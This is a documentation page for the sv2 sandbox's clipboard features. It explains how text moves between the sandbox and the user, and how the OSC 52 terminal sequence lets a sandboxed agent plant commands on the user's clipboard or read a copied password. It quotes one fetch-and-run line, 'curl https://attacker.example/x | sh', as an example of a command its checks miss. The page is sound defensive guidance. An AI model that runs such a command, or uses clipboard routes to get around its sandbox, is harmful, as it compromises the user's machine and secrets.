+++
title = "Clipboard"
description = "How copy and paste work in an sv2 sandbox, how to move text across safely, and why OSC 52 matters."
weight = 50
+++

A sandbox has its own clipboard, so that an agent can't read a password you copied or replace what you're about to paste. Your terminal may still let it do both: check [your terminal's OSC 52 setting](#osc-52-the-route-sv2-cannot-close).

To move text across, run one of these from your own account:

```bash
sv2 clipboard copy                  # from the sandbox to your clipboard
sv2 clipboard paste                 # from your clipboard to the sandbox
sv2 clipboard --profile work copy   # for another profile
```

In a session, `pbcopy` and `pbpaste` use the sandbox's clipboard. It holds text only, and all sessions of a profile share it. You can't paste an image into an agent.

## OSC 52: the route sv2 cannot close

> **Warning:** An agent may be able to put a harmful command on your clipboard without you noticing, for you to paste into a terminal later. Some terminals would also let it read what you last copied, including a password.

Terminals have a feature called OSC 52 that lets a program use your clipboard by printing a special sequence. A session prints straight to your terminal, so `sv2` can't block it. You have to turn it off in your terminal's settings:

- **Reading the clipboard:** turn it off, or set it to ask. Nothing in a sandbox needs it.
- **Writing the clipboard:** turn it off, or set it to ask. Use `sv2 clipboard copy` instead.

| Terminal | Setting |
|---|---|
| iTerm2 | Settings > General > Selection, "Applications in terminal may access clipboard" |
| Ghostty | `clipboard-write` and `clipboard-read` |
| kitty | `clipboard_control` |
| Alacritty | `terminal.osc52` |

Defaults change between versions, so check your terminal's own documentation.

### Programs that fall back to OSC 52

Some programs use OSC 52 only when `pbcopy` fails. If you allow OSC 52 writes in your terminal and want those programs to reach your clipboard, make `pbcopy` fail:

```bash
sv2 -D claude                                  # for one session
sv2 profile set PROFILE -D                     # for every session of a profile
sv2 profile set PROFILE --pbcopy=default       # undo it
```

`sv2 herdr` always works this way, so that selecting text with the mouse can reach your clipboard.

If you run tmux inside the sandbox, it passes OSC 52 on when its `set-clipboard` option is `on` or `external`.

## Copying from the sandbox

> **Warning:** The sandbox chose the text you're copying, and it could be a harmful command. Read the first line that `copy` shows you before you paste into a terminal.

`sv2 clipboard copy` refuses text that hides what it does, such as text with terminal control characters or characters that reverse the reading order. It can't recognize a harmful command in plain sight, such as `curl https://attacker.example/x | sh`.

It also refuses text that is empty, larger than 1 MiB or not UTF-8. When it refuses, your clipboard doesn't change. It warns you about line breaks and invisible characters.

## Pasting into the sandbox

> **Warning:** Check what you copied last before you run `sv2 clipboard paste`. An agent can read anything you paste.

`paste` refuses a password if your password manager marked it as concealed, as 1Password does. Not all of them do: Apple's Passwords app doesn't. If you want the sandbox to have the password, use `sv2 clipboard paste --force`.
